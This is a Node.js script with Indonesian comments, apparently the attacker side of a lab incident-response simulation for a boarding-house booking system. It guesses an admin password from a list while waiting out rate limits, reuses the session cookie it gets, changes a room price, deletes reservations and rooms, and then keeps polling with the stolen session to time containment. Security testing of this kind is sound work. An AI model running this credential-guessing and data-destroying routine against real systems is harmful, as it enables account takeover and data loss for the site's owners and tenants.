// Penyerang pada simulasi insiden (Fase 7): menebak password admin, mencuri sesi, lalu merusak data.
// MERUSAK DATA. Hanya untuk database uji, dan hanya menerima alamat rstay-proxy.
// Dijalankan oleh penguji lewat container di rstay-edge-net; lihat security/incident-simulation-report.md.
import https from 'node:https';

const ADMIN = 'admin@rstay.internal';
// Daftar kata sandi buatan untuk lab. Password admin lab sengaja dibuat lemah (urutan ke-8).
const TEBAKAN = [
  'admin12345', 'password123', 'rstay2026', 'adminrstay', 'kosadmin', 'qwerty12345',
  'Admin@12345', 'KosAdmin2026!', 'rahasia123', 'bismillah123',
];
const tunggu = (ms) => new Promise((r) => setTimeout(r, ms));
const catat = (...isi) => console.log(new Date().toISOString(), ...isi);

function kirim(method, path, { body, cookie } = {}) {
  return new Promise((selesai) => {
    const isi = body && JSON.stringify(body);
    const req = https.request(
      {
        hostname: 'rstay-proxy',
        method,
        path,
        rejectUnauthorized: false, // sertifikat lab self-signed
        headers: { 'user-agent': 'rstay-insiden/1.0', ...(isi && { 'content-type': 'application/json', 'content-length': Buffer.byteLength(isi) }), ...(cookie && { cookie }) },
      },
      (res) => {
        let teks = '';
        res.on('data', (d) => (teks += d));
        res.on('end', () => selesai({ status: res.statusCode, teks, cookie: res.headers['set-cookie']?.[0]?.split(';')[0] }));
      },
    );
    req.on('error', (e) => selesai({ status: e.code, teks: '' }));
    req.end(isi);
  });
}

let cookie;
for (const password of TEBAKAN) {
  let r;
  while ((r = await kirim('POST', '/api/v1/auth/login', { body: { email: ADMIN, password } })).status === 429) {
    catat('login admin -> 429, menunggu 6 detik');
    await tunggu(6000);
  }
  catat(`login admin -> ${r.status}`);
  if (r.status === 200) {
    cookie = r.cookie;
    break;
  }
}
if (!cookie) process.exit(1);

const daftar = await kirim('GET', '/api/v1/reservations?batas=50', { cookie });
const { data: reservasi = [], meta } = JSON.parse(daftar.teks);
catat(`membaca reservasi -> ${daftar.status}, ${reservasi.length} dari ${meta?.total} baris`);
catat(`mengubah harga kost-001 menjadi 100000 -> ${(await kirim('PATCH', '/api/v1/rooms/kost-001', { cookie, body: { price: 100000 } })).status}`);
for (const r of reservasi) catat(`hapus reservasi ${r.id} -> ${(await kirim('DELETE', `/api/v1/reservations/${r.id}`, { cookie })).status}`);
for (const k of ['kost-005', 'kost-006']) catat(`hapus kamar ${k} -> ${(await kirim('DELETE', `/api/v1/rooms/${k}`, { cookie })).status}`);

// Terus memakai sesi curian, untuk melihat kapan penahanan benar-benar berlaku
let terakhir;
for (let i = 0; i < 1800; i++) {
  const { status } = await kirim('GET', '/api/v1/reservations', { cookie });
  if (status !== terakhir) catat(`sesi curian dipakai -> ${status}`);
  terakhir = status;
  await tunggu(1000);
}
